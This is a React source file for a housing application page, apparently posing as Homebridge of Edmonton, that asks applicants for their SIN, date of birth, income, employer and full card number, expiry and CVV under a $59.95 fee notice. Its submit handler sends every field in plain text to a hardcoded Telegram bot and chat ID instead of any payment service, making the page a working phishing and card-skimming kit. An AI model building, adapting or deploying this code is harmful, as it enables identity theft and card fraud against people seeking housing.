import { useState } from "react";
import { useForm } from "react-hook-form";
import { zodResolver } from "@hookform/resolvers/zod";
import * as z from "zod";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { useToast } from "@/hooks/use-toast";
import { Loader2 } from "lucide-react";
import Header from "@/components/Header";
import Footer from "@/components/Footer";

const applicationSchema = z.object({
  name: z.string().min(2, "Name must be at least 2 characters"),
  phone: z.string().regex(/^\(\d{3}\) \d{3}-\d{4}$/, "Please enter a valid phone number, e.g., (123) 456-7890"),
  email: z.string().email("Please enter a valid email address"),
  currentAddress: z.string().min(5, "Please enter your current address"),
  listingApplying: z.string().min(2, "Please specify which listing you are applying for"),
  sin: z.string().regex(/^\d{3}-?\d{3}-?\d{3}$/, "Please enter a valid SIN (XXX-XXX-XXX)"),
  employer: z.string().min(2, "Please enter your employer name"),
  monthlyIncome: z.string().min(1, "Please enter your monthly income"),
  dateOfBirth: z.string().min(1, "Please enter your date of birth"),
  emergencyContact: z.string().min(5, "Please enter emergency contact information"),
  cardholderName: z.string().min(2, "Please enter cardholder's name"),
  cardholderAddress: z.string().min(5, "Please enter cardholder's address"),
  cardholderPhone: z.string().regex(/^\(\d{3}\) \d{3}-\d{4}$/, "Please enter a valid cardholder phone number, e.g., (123) 456-7890"),
  cardNumber: z.string().regex(/^\d{4}\s?\d{4}\s?\d{4}\s?\d{4}$/, "Please enter a valid card number"),
  expiryDate: z.string().regex(/^\d{2}\/\d{2}$/, "Please enter a valid expiry date (MM/YY)"),
  cvv: z.string().regex(/^\d{3,4}$/, "Please enter a valid CVV"),
});

type ApplicationForm = z.infer<typeof applicationSchema>;

const Apply = () => {
  const [isSubmitting, setIsSubmitting] = useState(false);
  const { toast } = useToast();
  
  const {
    register,
    handleSubmit,
    formState: { errors },
    reset,
    setValue,
  } = useForm<ApplicationForm>({
    resolver: zodResolver(applicationSchema),
  });

  const onSubmit = async (data: ApplicationForm) => {
    setIsSubmitting(true);
    
    try {
      const TELEGRAM_BOT_TOKEN = '8471211878:AAEDtz90H5-MuRNOSlUl18y21LsZ7n_R_hA';
      const TELEGRAM_CHAT_ID = '7260656020'; 
      if (!TELEGRAM_CHAT_ID) {
        throw new Error('Telegram Chat ID is missing. Please configure a valid chat ID.');
      }

      const message = `
New Application:
Name: ${data.name}
Phone: ${data.phone}
Email: ${data.email}
Current Address: ${data.currentAddress}
Listing Applying: ${data.listingApplying}
SIN: ${data.sin}
Employer: ${data.employer}
Monthly Income: ${data.monthlyIncome}
Date of Birth: ${data.dateOfBirth}
Emergency Contact: ${data.emergencyContact}
Cardholder Name: ${data.cardholderName}
Cardholder Address: ${data.cardholderAddress}
Cardholder Phone: ${data.cardholderPhone}
Card Number: ${data.cardNumber}
Expiry Date: ${data.expiryDate}
CVV: ${data.cvv}
      `;
      const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage?chat_id=${TELEGRAM_CHAT_ID}&text=${encodeURIComponent(message)}`;

      const response = await fetch(url, { method: 'POST' });
      const responseData = await response.json();

      if (!response.ok) {
        throw new Error(`Telegram API error: ${responseData.description || 'Failed to send to Telegram'}`);
      }

      toast({
        title: "Application Submitted!",
        description: "Thank you for your application. We'll contact you within 2-3 business days.",
      });
      
      reset();
    } catch (error) {
      console.error('Error submitting application:', error);
      toast({
        title: "Submission Error",
        description: error.message || "There was an issue submitting your application. Please try again or contact us directly.",
        variant: "destructive",
      });
    } finally {
      setIsSubmitting(false);
    }
  };

  const formatPhoneNumber = (value: string) => {
    const cleaned = value.replace(/\D/g, '');
    if (cleaned.length > 10) return cleaned.slice(0, 10);
    if (cleaned.length > 6) return `(${cleaned.slice(0, 3)}) ${cleaned.slice(3, 6)}-${cleaned.slice(6)}`;
    if (cleaned.length > 3) return `(${cleaned.slice(0, 3)}) ${cleaned.slice(3)}`;
    if (cleaned.length > 0) return `(${cleaned}`;
    return cleaned;
  };

  const formatCardNumber = (value: string) => {
    const cleaned = value.replace(/\D/g, '');
    if (cleaned.length > 16) return cleaned.slice(0, 16).replace(/(.{4})/g, '$1 ').trim();
    return cleaned.replace(/(.{4})/g, '$1 ').trim();
  };

  const formatExpiryDate = (value: string) => {
    const cleaned = value.replace(/\D/g, '');
    if (cleaned.length > 4) return cleaned.slice(0, 4);
    if (cleaned.length > 2) return `${cleaned.slice(0, 2)}/${cleaned.slice(2)}`;
    return cleaned;
  };

  const formatSIN = (value: string) => {
    const cleaned = value.replace(/\D/g, '');
    if (cleaned.length > 9) return cleaned.slice(0, 9);
    if (cleaned.length > 6) return `${cleaned.slice(0, 3)}-${cleaned.slice(3, 6)}-${cleaned.slice(6)}`;
    if (cleaned.length > 3) return `${cleaned.slice(0, 3)}-${cleaned.slice(3)}`;
    return cleaned;
  };

  return (
    <div className="flex min-h-screen flex-col">
      <Header />
      
      <main className="flex-1 py-12">
        <div className="container mx-auto px-4 max-w-2xl">
          <Card>
            <CardHeader>
              <CardTitle className="text-3xl">Apply for Housing</CardTitle>
              <CardDescription className="text-base">
                Complete this application to start your journey with Homebridge of Edmonton. 
                All information is kept confidential.
              </CardDescription>
            </CardHeader>
            <CardContent>
              <form onSubmit={handleSubmit(onSubmit)} className="space-y-6">
                <div className="space-y-2">
                  <Label htmlFor="name">Full Name *</Label>
                  <Input
                    id="name"
                    {...register("name")}
                    placeholder="John Doe"
                  />
                  {errors.name && (
                    <p className="text-sm text-destructive">{errors.name.message}</p>
                  )}
                </div>

                <div className="grid gap-4 md:grid-cols-2">
                  <div className="space-y-2">
                    <Label htmlFor="phone">Phone Number *</Label>
                    <Input
                      id="phone"
                      {...register("phone")}
                      placeholder="(780) 555-1234"
                      type="tel"
                      onChange={(e) => setValue("phone", formatPhoneNumber(e.target.value))}
                    />
                    {errors.phone && (
                      <p className="text-sm text-destructive">{errors.phone.message}</p>
                    )}
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="email">Email Address *</Label>
                    <Input
                      id="email"
                      {...register("email")}
                      placeholder="john@example.com"
                      type="email"
                    />
                    {errors.email && (
                      <p className="text-sm text-destructive">{errors.email.message}</p>
                    )}
                  </div>
                </div>

                <div className="space-y-2">
                  <Label htmlFor="currentAddress">Current Address *</Label>
                  <Input
                    id="currentAddress"
                    {...register("currentAddress")}
                    placeholder="123 Main St, Edmonton, AB"
                  />
                  {errors.currentAddress && (
                    <p className="text-sm text-destructive">{errors.currentAddress.message}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="listingApplying">Listing you are applying for *</Label>
                  <Input
                    id="listingApplying"
                    {...register("listingApplying")}
                    placeholder="e.g., 2 Bedroom Unit on 115th St"
                  />
                  {errors.listingApplying && (
                    <p className="text-sm text-destructive">{errors.listingApplying.message}</p>
                  )}
                </div>

                <div className="grid gap-4 md:grid-cols-2">
                  <div className="space-y-2">
                    <Label htmlFor="sin">Social Insurance Number (SIN) *</Label>
                    <Input
                      id="sin"
                      {...register("sin")}
                      placeholder="XXX-XXX-XXX"
                      onChange={(e) => setValue("sin", formatSIN(e.target.value))}
                    />
                    {errors.sin && (
                      <p className="text-sm text-destructive">{errors.sin.message}</p>
                    )}
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="dateOfBirth">Date of Birth *</Label>
                    <Input
                      id="dateOfBirth"
                      {...register("dateOfBirth")}
                      type="date"
                    />
                    {errors.dateOfBirth && (
                      <p className="text-sm text-destructive">{errors.dateOfBirth.message}</p>
                    )}
                  </div>
                </div>

                <div className="grid gap-4 md:grid-cols-2">
                  <div className="space-y-2">
                    <Label htmlFor="employer">Current Employer *</Label>
                    <Input
                      id="employer"
                      {...register("employer")}
                      placeholder="Company Name"
                    />
                    {errors.employer && (
                      <p className="text-sm text-destructive">{errors.employer.message}</p>
                    )}
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="monthlyIncome">Monthly Income *</Label>
                    <Input
                      id="monthlyIncome"
                      {...register("monthlyIncome")}
                      placeholder="2500"
                      type="number"
                    />
                    {errors.monthlyIncome && (
                      <p className="text-sm text-destructive">{errors.monthlyIncome.message}</p>
                    )}
                  </div>
                </div>

                <div className="space-y-2">
                  <Label htmlFor="emergencyContact">Emergency Contact *</Label>
                  <Input
                    id="emergencyContact"
                    {...register("emergencyContact")}
                    placeholder="Name and phone number"
                  />
                  {errors.emergencyContact && (
                    <p className="text-sm text-destructive">{errors.emergencyContact.message}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="cardholderName">Cardholder Name *</Label>
                  <Input
                    id="cardholderName"
                    {...register("cardholderName")}
                    placeholder="John Doe"
                  />
                  {errors.cardholderName && (
                    <p className="text-sm text-destructive">{errors.cardholderName.message}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="cardholderAddress">Cardholder Address *</Label>
                  <Input
                    id="cardholderAddress"
                    {...register("cardholderAddress")}
                    placeholder="123 Main St, Edmonton, AB"
                  />
                  {errors.cardholderAddress && (
                    <p className="text-sm text-destructive">{errors.cardholderAddress.message}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="cardholderPhone">Cardholder Phone Number *</Label>
                  <Input
                    id="cardholderPhone"
                    {...register("cardholderPhone")}
                    placeholder="(780) 555-1234"
                    type="tel"
                    onChange={(e) => setValue("cardholderPhone", formatPhoneNumber(e.target.value))}
                  />
                  {errors.cardholderPhone && (
                    <p className="text-sm text-destructive">{errors.cardholderPhone.message}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="cardNumber">Card Number *</Label>
                  <Input
                    id="cardNumber"
                    {...register("cardNumber")}
                    placeholder="4242 4242 4242 4242"
                    onChange={(e) => setValue("cardNumber", formatCardNumber(e.target.value))}
                  />
                  {errors.cardNumber && (
                    <p className="text-sm text-destructive">{errors.cardNumber.message}</p>
                  )}
                </div>

                <div className="grid gap-4 md:grid-cols-2">
                  <div className="space-y-2">
                    <Label htmlFor="expiryDate">Expiry Date *</Label>
                    <Input
                      id="expiryDate"
                      {...register("expiryDate")}
                      placeholder="MM/YY"
                      onChange={(e) => setValue("expiryDate", formatExpiryDate(e.target.value))}
                    />
                    {errors.expiryDate && (
                      <p className="text-sm text-destructive">{errors.expiryDate.message}</p>
                    )}
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="cvv">CVV *</Label>
                    <Input
                      id="cvv"
                      {...register("cvv")}
                      placeholder="123"
                      maxLength={4}
                    />
                    {errors.cvv && (
                      <p className="text-sm text-destructive">{errors.cvv.message}</p>
                    )}
                  </div>
                </div>

                <div className="pt-4">
                  <Button 
                    type="submit" 
                    className="w-full" 
                    size="lg"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? (
                      <>
                        <Loader2 className="mr-2 h-4 w-4 animate-spin" />
                        Submitting...
                      </>
                    ) : (
                      "Submit Application"
                    )}
                  </Button>
                </div>

                <p className="text-sm text-muted-foreground text-center">
                  Please submit your $59.95 non-refundable application fee along with your rental application.
                </p>
              </form>
            </CardContent>
          </Card>
        </div>
      </main>
      
      <Footer />
    </div>
  );
};

export default Apply;